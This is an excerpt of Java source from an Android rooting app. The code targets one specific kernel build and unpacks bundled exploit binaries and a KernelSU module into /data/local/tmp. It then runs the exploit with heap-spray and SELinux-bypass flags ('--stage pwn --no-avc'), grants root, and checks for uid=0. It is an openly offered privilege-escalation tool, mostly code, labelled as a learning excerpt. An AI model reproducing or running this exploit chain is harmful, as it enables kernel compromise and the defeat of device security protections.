// 节选：HenryRoot-Magic9 v1.41-magic9.10（源码提交 ef995b45）g890797 / AAP-125 适配
// 来源：app/src/com/aap/temproot/MainActivity.java、app/src/com/aap/temproot/Assets.java
// 仅作学习说明，不可单独编译；完整源码见 https://github.com/fengnanrui/HenryRoot-Magic9

// --- MainActivity.java：内核常量 ---
private static final String REL_125 =
        "6.12.81-android16-6-g890797cbdad4-abogki586174351-4k";

// supportsKernel(CHAIN_99491, kernel): 主链同时接受 g142 与 g890797
return REL.equals(kernel) || REL_125.equals(kernel);

// --- Assets.java：解出 HOneClick 2.1-beta2 AAP-125 资源 ---
private static final String[] FILES_125 = {
    "exp125", "ko_patch", "ko_syms-125.txt", "ksu-template-125.ko",
    "ksu_grant", "ksu_grant.sh", "root_stage.sh"
};

public static String extract125(Context ctx) throws IOException {
    File d = binDir(ctx, "bin125");
    for (String n : FILES_125) {
        copy(ctx, "cve125/" + n, new File(d, n));
    }
    copy(ctx, "ksud", new File(d, "ksud"));
    return d.getAbsolutePath();
}

// --- MainActivity.java：3b) g890797 / AAP-125 专用 99491 分支 ---
// 仅原版 KernelSU 官方管理器；固定 /data/local/tmp 文件名来自 HOneClick exp125。
if (REL_125.equals(targetKernelRelease)) {
    if (!KERNELSU_PKG.equals(chosen.pkg)) {
        append("[-] g890797 / AAP-125 适配目前仅支持 KernelSU 官方管理器\n");
        setStatus("状态：g890797 需要 KernelSU 官方管理器", "#D88F8F");
        handled = true;
        return;
    }
    append("[*] 使用 g890797 / AAP-125 适配载荷（Magic9）\n");
    String src125 = Assets.extract125(MainActivity.this);
    String mv125 = "mkdir -p " + WORK
            + " && rm -rf " + WORK + "/cache"
            + " && rm -f " + WORK + "/exp125 " + WORK + "/ko_patch "
            + WORK + "/ko_syms-125.txt " + WORK + "/ksu-template-125.ko "
            + WORK + "/ksud " + WORK + "/root_stage.sh "
            + WORK + "/ksu_grant " + WORK + "/ksu_grant.sh "
            + WORK + "/root_id " + WORK + "/ksu-patched-125.ko 2>/dev/null;"
            + " rm -f /data/local/tmp/exp125 /data/local/tmp/ko_patch "
            + "/data/local/tmp/ko_syms-125.txt /data/local/tmp/ksu-template-125.ko "
            + "/data/local/tmp/ksud /data/local/tmp/root_stage.sh "
            + "/data/local/tmp/ksu-patched-125.ko /data/local/tmp/root_id 2>/dev/null;"
            + " cp " + src125 + "/* " + WORK + "/"
            + " && cp " + WORK + "/ko_patch " + WORK + "/ko_syms-125.txt "
            + WORK + "/ksu-template-125.ko " + WORK + "/ksud "
            + WORK + "/root_stage.sh /data/local/tmp/"
            + " && chmod 755 " + WORK + "/exp125 " + WORK + "/ko_patch "
            + WORK + "/ksu_grant " + WORK + "/ksu_grant.sh "
            + WORK + "/ksud " + WORK + "/root_stage.sh "
            + "/data/local/tmp/ko_patch /data/local/tmp/ksud "
            + "/data/local/tmp/root_stage.sh"
            + " && chmod 644 " + WORK + "/ko_syms-125.txt "
            + WORK + "/ksu-template-125.ko "
            + "/data/local/tmp/ko_syms-125.txt "
            + "/data/local/tmp/ksu-template-125.ko";
    String mv125Out = Shell.exec(mv125);
    // ... 省略错误检查 ...
    String boot125 = firstLine(Shell.exec(
            "cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
    if (!boot125.isEmpty()) {
        Shell.exec("mkdir -p " + WORK
                + " && printf '%s\\n' '" + boot125 + "' > "
                + WORK + "/exp.bootid 2>&1");
    }
    String out125 = Shell.exec("cd " + WORK + " && HONOR_WORK=" + WORK
            + " ./exp125 --stage pwn --no-avc --spray 512 2>&1");
    append(out125);
    if (out125.contains("LOADKSU DONE module_live=1")) {
        String grant = Shell.exec("cd " + WORK + " && HONOR_WORK=" + WORK
                + " ./ksu_grant 2>&1");
        append(grant);
        String rootId = Shell.exec("cat " + WORK + "/root_id 2>&1");
        append("[*] root_id: " + firstLine(rootId) + "\n");
    } else {
        append("[-] 125 提权未检测到 LOADKSU DONE\n");
    }
    String su = Shell.exec("su -c id 2>&1");
    append("[*] su 检测: " + firstLine(su) + "\n");
    ok = su.contains("uid=0");
    return;
}
